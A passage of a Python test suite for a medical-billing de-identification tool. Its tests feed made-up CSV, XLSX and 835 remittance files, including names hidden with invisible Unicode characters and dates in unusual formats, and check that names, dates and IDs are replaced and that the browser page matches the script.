        lines.append('%d,"Samplemer, Quenna",SAMPLE PLAN A,03/%02d/2026,99214,82.00' % (9000 + n, n + 1))
    return 'report.csv', ('\n'.join(lines) + '\n').encode()


def test_a_header_printed_again_is_left_out():
    name, data = repeated_header_file()
    f = di.run(name, data, None, 7)
    out = table(pick(f, '-deidentified.csv'))
    assert len(out) == 11 and all(r[1] == 'SAMPLE PLAN A' for r in out[1:])
    assert '1 copy of the header row left out (the header printed again further down).' in pick(f, '-deid-record.txt')


# Every way of writing a date that the in-text rule replaces, in kept text and payer cells alike: a month word beside a
# day or a year, whatever of / . , - or a space sits between, and groups of digits. The watcher's tests run the same
# list through the leak check alone.
DATE_SHAPES = ['14th March 2026', '14MAR2026', 'Mar-14-2026', '3.14.2026', '3 14 2026', '2026.03.14', '14/Mar/1962',
               '14.Mar.1962', 'Mar/14/1962', 'March.14.1962', '3.14.26', '3/14.2026', '14MAR', 'Mar14', '14th of March 1962',
               '14,March 1962', '2026_03_14', 'Mar142026', '1962 03 14', '14th March', 'March-14', '14-Mar', '3/14',
               'Mar 14', '2026 Mar', '20260314', '3-14-26', 'Mar 14, 2026']
SHAPED = (['seen %s' % d for d in DATE_SHAPES[::2]] + ['%s posted' % d for d in DATE_SHAPES[1::2]]
          + ['member M1234567', 'acct smp1234567', 'ref 1234567B'])     # lowercase smp: no name rule


def shaped_file():
    lines = ['Enc#,Payer Name,DOS,CPT,Pay Amt,Remark']
    for n, cell in enumerate(SHAPED + ['co-16 n290 97', 'Paid as billed', 'v 2.0.1 at 10.1.12.34']):
        lines.append('%d,SAMPLE PLAN A,03/%02d/2026,99214,82.00,"%s"' % (9100 + n, n % 28 + 1, cell))
    return 'report.csv', ('\n'.join(lines) + '\n').encode()


def test_dates_and_long_numbers_in_more_shapes_go_from_kept_text():
    name, data = shaped_file()
    out = table(pick(di.run(name, data, {'Remark': 'keep'}, 7), '-deidentified.csv'))
    got = sorted(r[out[0].index('Remark')] for r in out[1:])
    assert got == sorted(['seen [date]'] * len(DATE_SHAPES[::2]) + ['[date] posted'] * len(DATE_SHAPES[1::2])
                         + ['member M[number]', 'acct smp[number]', 'ref [number]B', 'co-16 n290 97', 'Paid as billed',
                            'v 2.0.1 at [number]'])


def test_a_long_name_cell_finishes_quickly():
    import time
    lines = ['Enc#,Patient Name,Payer Name,DOS,CPT,Pay Amt'] + [
        '%d,"%s",SAMPLE PLAN A,03/%02d/2026,99214,82.00' % (9200 + n, 'Quorvel Priya ' * 20000 if n == 1 else 'Samplemer Quenna', n + 1)
        for n in range(4)]
    t = time.time()
    di.run('report.csv', ('\n'.join(lines) + '\n').encode(), None, 7)
    assert time.time() - t < 10


# Characters that show nothing come out of every cell as it is read, and other kinds of space read as a space, so
# neither can split a name the name checks would otherwise find: control and format characters (a zero-width space, a
# soft hyphen, a direction mark, a byte order mark, NUL) and the rest of what Unicode calls default-ignorable (a
# variation selector, a filler, a tag).
HIDDEN = (['Pri\u200bya Quorvel', 'Priya Quor\u00advel', '\u200fPriya Quorvel', 'Priya\u00a0Quorvel', '\ufeffPriya Quorvel',
           'Priya\u2009Quorvel', 'Pri\u2060ya Quor\u200dvel']
          + ['Pri%sya Quorvel' % c for c in '\u034f\ufe0f\u180b\u3164\u17b4\u2065\U000e0020\U000e0100\U0001d173\u061c\x00\x01\x7f\x80']
          + ['Priya%sQuorvel' % c for c in '\x0b\x0c\x1c\x85\u2028\u3000\u202f\u1680'])


def hidden_file(cell=None):
    """The patient's name typed into a payer cell with characters that show nothing or an odd space. Made up."""
    lines = ['Enc#,Patient Name,DOS,Payer Name,CPT,Pay Amt']
    for n in range(2 * len(HIDDEN)):
        payer = (cell or HIDDEN[n // 2]) if n % 2 else 'SAMPLE PLAN A'
        lines.append('%d,"QUORVEL, PRIYA",03/%02d/2026,%s,99214,82.00' % (9000 + n, n % 28 + 1, payer))
    return 'report.csv', ('\n'.join(lines) + '\n').encode()


@pytest.mark.parametrize('cell', HIDDEN)
def test_a_name_written_with_hidden_characters_is_still_hidden(cell):
    name, data = hidden_file(cell)
    out = table(pick(di.run(name, data, None, 7), '-deidentified.csv'))
    assert {r[out[0].index('Payer Name')] for r in out[1:]} == {'SAMPLE PLAN A', '[name] [name]'}


# A character that shows nothing between two words, not inside one: taken out, it would run them together, so the
# name checks read each such character both ways, as nothing and as a space, in every combination when a cell has a few.
BETWEEN = '\x00\x01\x7f\x9f\u00ad\u034f\u180b\u200b\u200d\u2060\u2065\u3164\ufe0f\ufeff\U000e0020\U000e0100'
HIDDEN_BETWEEN = (['Priya%sQuorvel' % c for c in BETWEEN]
                  + ['Pri\u200bya\u200bQuorvel', 'Pri\u00adya\u2060Quor\u200bvel'])     # inside one word and between two


def hidden_between_file(cell=None):
    """The patient's name typed into a payer cell and a remark with a character that shows nothing between first and
    last name, and a line whose name cell has one there. Made up."""
    lines = ['Enc#,Patient Name,DOS,Payer Name,CPT,Pay Amt,Remark']
    for n in range(2 * len(HIDDEN_BETWEEN)):
        typed = cell or HIDDEN_BETWEEN[n // 2]
        payer, remark = (typed, 'seen %s today' % typed.lower()) if n % 2 else ('SAMPLE PLAN A', 'seen today')
        lines.append('%d,"QUORVEL, PRIYA",03/%02d/2026,%s,99214,82.00,%s' % (9000 + n, n % 28 + 1, payer, remark))
    lines.append('9900,Zenna\u200bAmbrel,03/02/2026,ZENNA AMBREL,99213,70.00,seen today')
    return 'report.csv', ('\n'.join(lines) + '\n').encode()


@pytest.mark.parametrize('cell', HIDDEN_BETWEEN)
def test_a_character_that_shows_nothing_between_two_names_still_hides_them(cell):
    name, data = hidden_between_file(cell)
    out = table(pick(di.run(name, data, {'Remark': 'keep'}, 7), '-deidentified.csv'))
    payer, remark = out[0].index('Payer Name'), out[0].index('Remark')
    assert {r[payer] for r in out[1:]} == {'SAMPLE PLAN A', '[name]', '[name] [name]'}
    assert {r[remark] for r in out[1:]} == {'seen today', 'seen [name] today'}


# A CSV saved in the Windows character set: its curly apostrophes, dashes and bullets read as punctuation, so they
# still part two words, in the name column and in a payer cell, and a dash or curly apostrophe may sit between two
# words of a name. Made up.
WINDOWS = [('O\u2019QUORVEL, PRIYA', "SELECT PLAN PRIYA O'QUORVEL", "SELECT PLAN [name] O'[name]"),
           ('O\u2019QUORVEL, PRIYA', 'SELECT PLAN PRIYA O\u2019QUORVEL', 'SELECT PLAN [name] O\u2019[name]'),
           ('QUORVEL\u2013ZIM, PRIYA', 'PRIYA QUORVEL', '[name] [name]'),
           ('ZORVIA, QUENNA', 'Quenna\u2013Zorvia \u2022 SAMPLE PLAN\u2122 \u2014 HMO',
            '[name]\u2013[name] \u2022 SAMPLE PLAN\u2122 \u2014 HMO')]


def windows_file():
    lines = ['Enc#,Patient Name,DOS,Payer Name,CPT,Pay Amt']
    for n in range(4 * len(WINDOWS)):
        patient, payer, _ = WINDOWS[n % len(WINDOWS)]
        lines.append('%d,"%s",03/%02d/2026,"%s",99214,82.00' % (9300 + n, patient, n + 1, payer if n < 12 else 'SAMPLE PLAN A'))
    return 'report.csv', ('\n'.join(lines) + '\n').encode('cp1252')


def test_a_windows_csv_reads_its_punctuation_as_punctuation():
    name, data = windows_file()
    assert b'\x92' in data and b'\x96' in data and b'\x95' in data
    out = table(pick(di.run(name, data, None, 7), '-deidentified.csv'))
    assert {r[out[0].index('Payer Name')] for r in out[1:]} == {w[2] for w in WINDOWS} | {'SAMPLE PLAN A'}


# A month word beside a day or a year is a date, but a code or a plan number after one isn't (Oct 92134, June 3000
# HMO), and nor is a code before may. Made up.
MONTH_CODES = [('SAMPLE PLAN GRP OCT 92134', 'SAMPLE PLAN GRP OCT 92134'), ('JUNE 3000 HMO', 'JUNE 3000 HMO'),
               ('SAMPLE PLAN 99213 MAY BE BILLED', 'SAMPLE PLAN 99213 MAY BE BILLED'),
               ('SAMPLE PLAN EFF MAR 2026', 'SAMPLE PLAN EFF [date]'), ('SAMPLE PLAN EFF OCT 9 2026', 'SAMPLE PLAN EFF [date]')]


def month_codes_file():
    lines = ['Enc#,DOS,Payer Name,CPT,Pay Amt']
    for n in range(4 * len(MONTH_CODES)):
        lines.append('%d,03/%02d/2026,%s,99214,82.00' % (9400 + n, n % 28 + 1, MONTH_CODES[n % len(MONTH_CODES)][0]))
    return 'report.csv', ('\n'.join(lines) + '\n').encode()


def test_a_code_after_a_month_word_stays_and_a_month_beside_a_day_or_year_goes():
    out = table(pick(di.run(*month_codes_file(), None, 7), '-deidentified.csv'))
    assert {r[out[0].index('Payer Name')] for r in out[1:]} == {m[1] for m in MONTH_CODES}


# A character that shows nothing beside a date, a number or a person label in a kept cell, or inside one: taken out,
# it could run the value into the word beside it, or put a split one back together, so every rule for kept cells
# reads the cell both ways. The label rule runs before the name readings, so a third word after a label goes too, and
# a self-pay cell is read both ways as well. Made up.
BESIDE = [('SAMPLE PLAN A 7\u200b03/14/1962', 'SAMPLE PLAN A 7[date]'),
          ('SAMPLE PLAN A DOB\u200bMAR 14 1962', 'SAMPLE PLAN A DOB[date]'),
          ('SAMPLE PLAN A ID 9\u200b123-45-6789', 'SAMPLE PLAN A ID 9[number]'),
          ('SAMPLE PLAN A PH 7\u200b512-555-0134', 'SAMPLE PLAN A PH 7[phone]'),
          ('SAMPLE PLAN A\u200bPatient: Zenna Ambrel', 'SAMPLE PLAN APatient: [name]'),
          ('SAMPLE PLAN A DOB 03/1\u200b4/1962', 'SAMPLE PLAN A DOB [date]'),
          ('SAMPLE PLAN A ID 123-4\u00ad5-6789', 'SAMPLE PLAN A ID [number]'),
          ('SAMPLE PLAN A PH 512-55\u20605-0134', 'SAMPLE PLAN A PH [phone]'),
          ('SAMPLE PLAN A Pat\u200bient: Zenna Ambrel', 'SAMPLE PLAN A Patient: [name]'),
          ('SAMPLE PLAN A 7\u200b03/1\u00ad4/1962', 'SAMPLE PLAN A 7[date]'),
          ('SAMPLE PLAN A zenna\u200b@example.com', 'SAMPLE PLAN A [email]'),
          ('SAMPLE PLAN A MBR 1234\u200b567', 'SAMPLE PLAN A MBR [number]'),
          ('Patient: Priya\u200bQuorvel Zed', 'Patient: [name]'),
          ('CASH\u200bAMBREL', 'Self pay'),
          ('5125550134\u200b.50', '[number].50'),
          ('123456789\u200b0.00', '[number].00'),
          ('2048193\u200b82.00', '[number].00'),
          ('$1,234\u200b.56', '$1,234.56'),
          ('123456789.50\u200b', '[number].50'),
          ('\u00ad$1,234.56', '$1,234.56')]
BESIDE_KEPT = [('ref 1234\u200b5 today', 'ref [number] today'), ('seen 7\u200b03/14/1962', 'seen 7[date]'),
               ('seen today', 'seen today')]
# An amount column: a cell that held a character that shows nothing is never let through as a plain number.
BESIDE_AMOUNT = [('82.00', '82.00'), ('2048193\u200b82.00', '[number].00'), ('1,234\u200b.56', '1,234.56'),
                 ('\ufeff204819380.00', '[number].00'), ('82.00\u200b', '82.00')]


def beside_file():
    lines = ['Enc#,Patient Name,DOS,Payer Name,CPT,Pay Amt,Remark']
    for n in range(2 * len(BESIDE)):
        lines.append('%d,"QUORVEL, PRIYA",03/%02d/2026,"%s",99214,"%s",%s' % (
            9500 + n, n % 28 + 1, BESIDE[n % len(BESIDE)][0], BESIDE_AMOUNT[n % len(BESIDE_AMOUNT)][0],
            BESIDE_KEPT[n % len(BESIDE_KEPT)][0]))
    return 'report.csv', ('\n'.join(lines) + '\n').encode()


def test_a_value_beside_or_inside_a_character_that_shows_nothing_is_still_replaced():
    out = table(pick(di.run(*beside_file(), {'Remark': 'keep'}, 7), '-deidentified.csv'))
    assert {r[out[0].index('Payer Name')] for r in out[1:]} == {b[1] for b in BESIDE}
    assert {r[out[0].index('Remark')] for r in out[1:]} == {b[1] for b in BESIDE_KEPT}
    assert {r[out[0].index('Pay Amt')] for r in out[1:]} == {b[1] for b in BESIDE_AMOUNT}


def bom_mid_file():
    """A byte order mark at the start of a line in the middle of the file, as joining two exports can leave."""
    lines = ['Enc#,DOS,Payer Name,CPT,Pay Amt'] + ['%s%d,03/%02d/2026,SAMPLE PLAN A,99214,82.00' % (
        '\ufeff' if n == 5 else '', 9100 + n % 6, n + 1) for n in range(12)]
    return 'report.csv', ('\n'.join(lines) + '\n').encode()


def test_a_byte_order_mark_mid_file_doesnt_make_a_second_visit():
    f = di.run(*bom_mid_file(), None, 7)
    key = [r for r in table(pick(f, '-visit-code-key.csv'))[1:] if r[0] == 'Enc#']
    assert sorted(r[1] for r in key) == [str(9100 + n) for n in range(6)]


def resaved_xlsx():
    """The sample workbook as another program saves it: visit numbers as number cells written 4410037.0."""
    parts = _xlsx_parts()
    sheet = re.sub(r'<c r="(A[0-9]+)" t="inlineStr"><is><t>([0-9]+)</t></is></c>', r'<c r="\1"><v>\2.0</v></c>',
                   parts['xl/worksheets/sheet1.xml'].decode())
    sheet = re.sub(r'<c r="(E[0-9]+)" t="inlineStr"><is><t>([0-9]+)</t></is></c>', r'<c r="\1"><v>\2.0</v></c>', sheet)
    parts['xl/worksheets/sheet1.xml'] = sheet.encode()
    return 'report.xlsx', _xlsx_from(parts)


def test_whole_numbers_written_with_a_trailing_zero_read_as_whole_numbers():
    name, data = resaved_xlsx()
    sheet = _xlsx_parts(data)['xl/worksheets/sheet1.xml']
    assert b'<v>4410037.0</v>' in sheet and b'<v>99214.0</v>' in sheet
    assert di.run(name, data, None, 5) == di.run(name, SAMPLE_XLSX.read_bytes(), None, 5)
    amounts = _xlsx_parts()['xl/worksheets/sheet1.xml']
    assert b'<v>40.00</v>' in amounts                      # an amount written with cents keeps them
    assert '40.00' in pick(di.run(name, data, None, 5), '-deidentified.csv')


def test_a_visit_number_written_with_a_trailing_zero_gets_one_code():
    lines = ['Enc#,DOS,Payer Name,CPT,Pay Amt'] + ['%s,03/%02d/2026,SAMPLE PLAN A,99214,82.00' % (
        '9200.0' if n % 2 else ' 9200', n + 1) for n in range(12)]
    f = di.run('report.csv', ('\n'.join(lines) + '\n').encode(), None, 7)
    assert len({r[0] for r in table(pick(f, '-deidentified.csv'))[1:]}) == 1
    assert [r[1] for r in table(pick(f, '-visit-code-key.csv'))[1:] if r[0] == 'Enc#'] == ['9200']


NEW_SHAPES = {'out-of-order': out_of_order_xlsx, 'hidden-first': hidden_first_xlsx, 'utf16': utf16_file,
              'repeated-header': repeated_header_file, 'shaped': shaped_file,
              'hidden': hidden_file, 'bom-mid': bom_mid_file, 'resaved': resaved_xlsx,
              'hidden-between': hidden_between_file, 'windows-1252': windows_file, 'month-codes': month_codes_file,
              'beside': beside_file}


@pytest.mark.parametrize('case', list(NEW_SHAPES))
def test_page_matches_script_on_files_written_another_way(browser, case):
    name, data = NEW_SHAPES[case]()
    ov = {'Remark': 'keep'} if case in ('shaped', 'hidden-between', 'beside') else {}
    py = di.run(name, data, ov, 42)
    ctx, page, log = open_page(browser, PAGE.as_uri())
    js = page.evaluate("""async ([name, b64, ov]) => {
        const u8 = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
        return (await window.deidentify.run(name, u8, ov, 42)).files; }""", [name, base64.b64encode(data).decode(), ov])
    ctx.close()
    assert js == py


@pytest.mark.parametrize('case', DAMAGED + ['more cells than the header'])
def test_page_stops_on_a_damaged_or_wide_file_like_the_script(browser, case):
    name, data = wide_file() if case == 'more cells than the header' else ('report.xlsx', damaged_xlsx(case))
    with pytest.raises(di.Stopped) as e:
        di.run(name, data, None, 42)
    ctx, page, log = open_page(browser, PAGE.as_uri())
    msg = page.evaluate("""async ([name, b64]) => {
        const u8 = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
        try { await window.deidentify.run(name, u8, {}, 42); return 'ran'; } catch (e) { return e.message; } }""",
                        [name, base64.b64encode(data).decode()])
    ctx.close()
    assert msg == str(e.value)


# ---------- 835 remittance files (ERAs). Every name, number and payer is made up. ----------
SAMPLE_835 = SAMPLE / 'sample-remit.835'
REMIT_PEOPLE = re.compile(r'QUELL|VANTREE|TAVISHOLT|AMBREL|ORMSBEL|KESTRAVEN|MIRELLO|DUNSAPP|HOLLIVER|PRESKETT|'
                          r'CORVANNE|LISTWICK|ZORVI|OSWIN|BRAMMEL|LISANDRA|TEOVAN|MAREN|CALLOWAY|JUNETTE|PERRIN|ODALYS', re.I)
REMIT_NEVER = ['SMPMB', 'SMPGRP', 'SMPMRN', 'SMPLN', 'SMPENC', 'SAMPLEEFT', '8005550134', '7712093411', '8801234556',
               'SAMPLE PLAZA', 'SAMPLE AVENUE', '93065', 'SMPPLB', '1999999984', '99110770']


def remit(segments, el='*', cm=':', term='~\n', pad=True):
    """A small made-up 835 from segments written with * and :, in whatever separators are asked for."""
    isa = ('ISA*00*          *00*          *ZZ*SAMPLESENDER   *ZZ*SAMPLEGRP      *260101*1200*^*00501*000000001*0*T*:'
           if pad else 'ISA*00**00**ZZ*S*ZZ*R*260101*1200*^*00501*1*0*T*:')
    out = [isa] + ['ST*835*0001', 'BPR*I*100*C*ACH************20260210', 'TRN*1*SAMPLETRN771*1', 'N1*PR*SAMPLE PLAN Q'] + \
        segments + ['SE*9*0001', 'IEA*1*000000001']
    return term.join(x.replace('*', el).replace(':', cm) for x in out).encode() + term.encode()


ONE_CLAIM = ['CLP*SMPENC40817*1*300*180*20*12*991100034455*11*1', 'CAS*OA*23*15',
             'NM1*QC*1*VANTREE*OSWIN*T***MI*SMPMB120934', 'NM1*IL*1*VANTREE*BRAMMEL****MI*SMPMB120900',
             'NM1*74*1*VANTRE*OSWIN', 'NM1*82*1*PROVIDER ONE*SAMPLE****XX*1999999992', 'MOA***MA01*N4',
             'REF*EA*SMPMRN43321', 'DTM*050*20260115', 'DTM*232*20260110',
             'SVC*HC:99214:25*200*120**1', 'DTM*472*20260110', 'CAS*CO*45*60', 'CAS*PR*3*20', 'AMT*B6*140', 'LQ*HE*N130',
             'SVC*HC:81002*100*60**1*HC:81003', 'DTM*472*20260111', 'CAS*CO*45*30*1*97*10', 'AMT*B6*60',
             'CLP*SMPENC40818*4*90*0*0*12*991100034456*11*1', 'CAS*CO*29*90', 'NM1*QC*1*TAVISHOLT*MAREN', 'DTM*232*20260105']


def test_an_835_becomes_one_line_per_service_line():
    f = di.run('QUELLWRIGHT ZORVIA remit.835', SAMPLE_835.read_bytes(), None, 7)
    assert list(f) == ['remit-deidentified.csv', 'remit-deid-record.txt', 'remit-visit-code-key.csv']
    copy, rec, key = pick(f, '-deidentified.csv'), pick(f, '-deid-record.txt'), pick(f, '-visit-code-key.csv')
    out = table(copy)
    raw = SAMPLE_835.read_text(encoding='utf-8')
    assert len(out) - 1 == raw.count('\nSVC*') + 1                  # one claim has no service line
    for h in ('Patient Name', 'Insured Name', 'Corrected Name', 'Received Date', 'Check Date'):
        assert h not in out[0] and '- %s: dropped' % h in rec
    for h in ('Claim #', 'Member ID', 'Insured ID', 'Payer Claim #', 'Check #'):
        assert '- %s: replaced with random codes' % h in rec
        assert all(re.fullmatch(r'[A-Z][0-9]{4}', r[out[0].index(h)]) for r in out[1:] if r[out[0].index(h)])
    assert {r[out[0].index('DOS')] for r in out[1:]} == {'2026'} and 'Days from DOS to Check Date' in out[0]
    assert not REMIT_PEOPLE.search(copy + rec) and not any(v in copy + rec for v in REMIT_NEVER)
    assert 'Input: an X12 835 remittance file (an ERA)' in rec and 'Rows: 32, one per service line.' in rec
    assert '16-17. Biometric identifiers and photos: none in a remittance file.' in rec
    assert 'Claim #,SMPENC52013,' in key and 'SMPMB' in key        # the key holds what the codes replaced


def test_an_835_keeps_codes_and_amounts_and_puts_claim_adjustments_on_the_first_line():
    f = di.run('remit.835', remit(ONE_CLAIM), None, 7)
    out = table(pick(f, '-deidentified.csv'))
    rows = [dict(zip(out[0], r)) for r in out[1:]]
    first = next(r for r in rows if r['CPT'] == '99214')
    second = next(r for r in rows if r['CPT'] == '81002')
    denied = next(r for r in rows if r['Claim Status'] == '4')
    assert (first['Modifiers'], first['Billed Amt'], first['Pay Amt'], first['Alwd Amt'], first['Pat Amt']) == \
        ('25', '200', '120', '140', '20.00')
    assert (first['Adj Reason Cd 1'], first['Adj Amt 1'], first['Adj Reason Cd 2'], first['Adj Amt 2']) == \
        ('CO-45', '60', 'PR-3', '20')
    assert (first['Remark Cds'], first['Claim Remark Cds'], first['Claim Adj Reason Cds'], first['Claim Adj Amt']) == \
        ('N130', 'MA01 N4', 'OA-23', '15.00')
    assert (second['Submitted Code'], second['Adj Reason Cd 2'], second['Claim Adj Amt']) == ('81003', 'CO-97', '')
    assert first['Claim #'] == second['Claim #'] and first['Member ID'] == second['Member ID'] != ''
    assert first['Rendering Provider'] == 'PROVIDER ONE, SAMPLE' and first['Payer Name'] == 'SAMPLE PLAN Q'
    assert (first['Days from DOS to Check Date'], second['Days from DOS to Check Date']) == ('31', '30')
    assert (denied['Billed Amt'], denied['Pay Amt'], denied['CPT'], denied['Claim Adj Reason Cds'], denied['Claim Adj Amt'],
            denied['Days from DOS to Check Date']) == ('90', '0', '', 'CO-29', '90.00', '36')


@pytest.mark.parametrize('el,cm,term,pad', [('|', '>', '\n', True), ('*', ':', '~', False), ('!', '\\', '\r\n', False),
                                            ('\x1d', '\x1f', '\x1c', True)])
def test_an_835_written_with_other_separators_reads_the_same(el, cm, term, pad):
    want = di.run('remit.835', remit(ONE_CLAIM), None, 7)
    assert di.run('remit.835', remit(ONE_CLAIM, el, cm, term, pad), None, 7) == want


@pytest.mark.parametrize('text', ['ISA*00*  *00', 'ISA*00*          *00*          *ZZ*SAMPLESENDER   *ZZ*R*2601',
                                  'ISA*00*0*0*0*0*0*0*0*0*0*0*0*0*0*0*0*A~ST*835', 'ISA*00*0*0*0*0*0*0*0*0*0*0*0*0*0*0*:*'])
def test_a_damaged_835_stops_with_its_own_message(text):
    with pytest.raises(di.Stopped) as e:
        di.run('remit.835', text.encode(), None, 7)
    assert str(e.value) == di.X12_UNREADABLE and di.stop_text(e.value) == di.X12_UNREADABLE


def test_a_csv_whose_first_cell_starts_with_isa_is_still_a_csv():
    lines = ['ISA,Payer Name,DOS,CPT,Pay Amt'] + ['%d,SAMPLE PLAN A,03/%02d/2026,99214,82.00' % (4410 + n, n + 1) for n in range(6)]
    f = di.run('report.csv', ('\n'.join(lines) + '\n').encode(), None, 7)
    assert 'Input: a CSV file.' in pick(f, '-deid-record.txt')


def test_an_835_with_no_claims_gives_a_copy_with_no_rows():
    f = di.run('remit.835', remit([]), None, 7)
    assert len(table(pick(f, '-deidentified.csv'))) == 1 and 'Rows: 0, one per service line.' in pick(f, '-deid-record.txt')


def test_an_835_saved_as_windows_1252_reads_its_accented_names():
    data = remit(ONE_CLAIM).decode().replace('VANTREE', 'VANTRÉÑA').encode('cp1252')
    f = di.run('remit.835', data, None, 7)
    assert 'VANTR' not in ''.join(f.values()).replace(pick(f, '-visit-code-key.csv'), '')


def wrapped(data, width, nl='\r\n'):
    """An 835 hard-wrapped at a fixed width, as some systems send them: its own line breaks out, then one every width
    characters, wherever that falls."""
    t = data.decode().replace('\n', '')
    return nl.join(t[k:k + width] for k in range(0, len(t), width)).encode() + nl.encode()


# 80 and 132 are the usual widths. With the padded ISA, a break at 104 falls just before its component separator, and
# one at 105 between that separator and the terminator.
@pytest.mark.parametrize('width,nl', [(80, '\r\n'), (80, '\n'), (132, '\r\n'), (104, '\n'), (105, '\r\n'), (7, '\n')])
def test_a_wrapped_835_reads_like_the_same_file_unwrapped(width, nl):
    want = di.run('remit.835', remit(ONE_CLAIM), None, 7)
    assert di.run('remit.835', wrapped(remit(ONE_CLAIM, term='~'), width, nl), None, 7) == want


def test_an_835_ended_by_line_breaks_is_not_read_as_wrapped():
    want = di.run('remit.835', remit(ONE_CLAIM), None, 7)
    assert di.run('remit.835', remit(ONE_CLAIM, term='\r\n'), None, 7) == want
    assert di.run('remit.835', remit(ONE_CLAIM, term='\n\n'), None, 7) == want


CLAIM_837 = ['ST*837*0001*005010X222A1', 'BHT*0019*00*SMP0001*20260101*1200*CH', 'NM1*41*2*SAMPLE BILLING*****46*SMP41',
             'NM1*IL*1*VANTREE*OSWIN****MI*SMPMB120934', 'CLM*SMPENC40817*200***11:B:1*Y*A*Y*Y',
             'SV1*HC:99214*200*UN*1***1', 'SE*7*0001']


def test_an_x12_file_that_is_not_an_835_stops_with_its_own_message():
    isa = remit([]).decode().split('~')[0]
    data = ('~\n'.join([isa, 'GS*HC*S*R*20260101*1200*1*X*005010X222A1'] + CLAIM_837 + ['GE*1*1', 'IEA*1*000000001']) + '~\n').encode()
    with pytest.raises(di.Stopped) as e:
        di.run('claims.edi', data, None, 7)
    assert str(e.value) == di.X12_NOT_835 and di.stop_text(e.value) == di.X12_NOT_835
    with pytest.raises(di.Stopped) as e:                # an 835 with an 837 inside it stops too
        di.run('remit.835', remit(ONE_CLAIM[:3] + CLAIM_837), None, 7)
    assert str(e.value) == di.X12_NOT_835


def test_two_835s_joined_with_the_same_separators_read_as_one():
    one = table(pick(di.run('remit.835', remit(ONE_CLAIM), None, 7), '-deidentified.csv'))
    two = table(pick(di.run('remit.835', remit(ONE_CLAIM) + remit(ONE_CLAIM), None, 7), '-deidentified.csv'))
    assert two[0] == one[0] and len(two) - 1 == 2 * (len(one) - 1)


@pytest.mark.parametrize('el,cm,term', [('|', ':', '~\n'), ('*', ':', '\n'), ('*', '>', '~\n'), ('*', ':', '!')])
def test_two_835s_joined_with_other_separators_stop(el, cm, term):
    with pytest.raises(di.Stopped) as e:
        di.run('remit.835', remit(ONE_CLAIM) + remit(ONE_CLAIM, el, cm, term), None, 7)
    assert str(e.value) == di.X12_MIXED and di.stop_text(e.value) == di.X12_MIXED


def test_a_later_835_run_on_from_the_one_before_or_after_a_stray_character_stops():
    run_on = remit(ONE_CLAIM, term='\n')[:-1] + remit(ONE_CLAIM, '|', ':', '~')     # no line break after the first IEA
    after_bom = remit(ONE_CLAIM) + '\ufeff'.encode() + remit(ONE_CLAIM, '|', '>', '~\n')
    for data in (run_on, after_bom):
        with pytest.raises(di.Stopped) as e:
            di.run('remit.835', data, None, 7)
        assert str(e.value) == di.X12_MIXED
    one = table(pick(di.run('remit.835', remit(ONE_CLAIM), None, 7), '-deidentified.csv'))
    for data in (remit(ONE_CLAIM)[:-2] + remit(ONE_CLAIM), remit(ONE_CLAIM) + '\ufeff'.encode() + remit(ONE_CLAIM)):
        two = table(pick(di.run('remit.835', data, None, 7), '-deidentified.csv'))    # the same separators read on
        assert len(two) - 1 == 2 * (len(one) - 1)


def test_a_name_ending_in_isa_is_not_a_later_835():
    segs = [x.replace('*OSWIN*T', '*LISA*12') for x in ONE_CLAIM]
    out = table(pick(di.run('remit.835', remit(segs), None, 7), '-deidentified.csv'))
    assert len(out) == 4


def test_a_service_line_with_no_units_counts_one():
    out = table(pick(di.run('remit.835', remit(ONE_CLAIM[:3] + ['SVC*HC:99213*100*80', 'SVC*HC:36415*10*5**0']), None, 7),
                     '-deidentified.csv'))
    assert [r[out[0].index('Units')] for r in out[1:]] == ['1', '0']    # the 835 guide: left out, it is one


@pytest.mark.parametrize('sep', ['\u00a7', '\U0001f600'])
def test_a_separator_outside_ascii_is_not_read_as_an_835(sep):
    text = remit(ONE_CLAIM).decode().replace('*', sep)
    assert not di.is_x12(text)


def test_the_page_takes_an_835():
    src = PAGE.read_text()
    accept = re.search(r'id="report-file" type="file" accept="([^"]+)"', src).group(1).split(',')
    assert {'.835', '.edi', '.era', '.x12', '.rmt', '.txt'} <= set(accept)


REMIT_SHAPES = {'835-sample': lambda: (SAMPLE_835.name, SAMPLE_835.read_bytes()),
                '835-small': lambda: ('remit.835', remit(ONE_CLAIM)),
                '835-pipes': lambda: ('remit.edi', remit(ONE_CLAIM, '|', '>', '\n', False)),
                '835-controls': lambda: ('remit.era', remit(ONE_CLAIM, '\x1d', '\x1f', '\x1c')),
                '835-empty': lambda: ('remit.x12', remit([])),
                '835-windows-1252': lambda: ('remit.rmt', remit(ONE_CLAIM).decode().replace('VANTREE', 'VANTRÉÑA').encode('cp1252')),
                '835-payer-sample': lambda: ('remit.835', (ROOT / 'sample-data' / '835' / 'sample-a-2026-05-08.835').read_bytes()),
                '835-wrapped-80': lambda: ('remit.edi', wrapped(SAMPLE_835.read_bytes().replace(b'~\n', b'~'), 80)),
                '835-wrapped-isa': lambda: ('remit.edi', wrapped(remit(ONE_CLAIM, term='~'), 105, '\n')),
                '835-joined': lambda: ('remit.835', remit(ONE_CLAIM) + SAMPLE_835.read_bytes()),
                '835-no-units': lambda: ('remit.835', remit(ONE_CLAIM[:3] + ['SVC*HC:99213*100*80'])),
                '835-joined-run-on': lambda: ('remit.835', remit(ONE_CLAIM)[:-2] + remit(ONE_CLAIM)),
                '835-joined-after-bom': lambda: ('remit.835', remit(ONE_CLAIM) + '\ufeff'.encode() + SAMPLE_835.read_bytes()),
                '835-name-lisa': lambda: ('remit.835', remit([x.replace('*OSWIN*T', '*LISA*12') for x in ONE_CLAIM]))}


@pytest.mark.parametrize('case', list(REMIT_SHAPES))
def test_page_matches_script_on_835_files(browser, case):
    name, data = REMIT_SHAPES[case]()
    py = di.run(name, data, {}, 42)
    ctx, page, log = open_page(browser, PAGE.as_uri())
    js = page.evaluate("""async ([name, b64]) => {
        const u8 = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
        return (await window.deidentify.run(name, u8, {}, 42)).files; }""", [name, base64.b64encode(data).decode()])
    ctx.close()
    assert js == py


STOP_SHAPES = {'damaged': (b'ISA*00*  *00', di.X12_UNREADABLE),
               'cut-after-isa16': (b'ISA*00*0*0*0*0*0*0*0*0*0*0*0*0*0*0*:', di.X12_UNREADABLE),
               'an-837': ((remit([]).decode().split('~')[0] + '~' + '~'.join(CLAIM_837) + '~').encode(), di.X12_NOT_835),
               'joined-other-separators': (remit(ONE_CLAIM) + remit(ONE_CLAIM, '|', '>', '\n'), di.X12_MIXED),
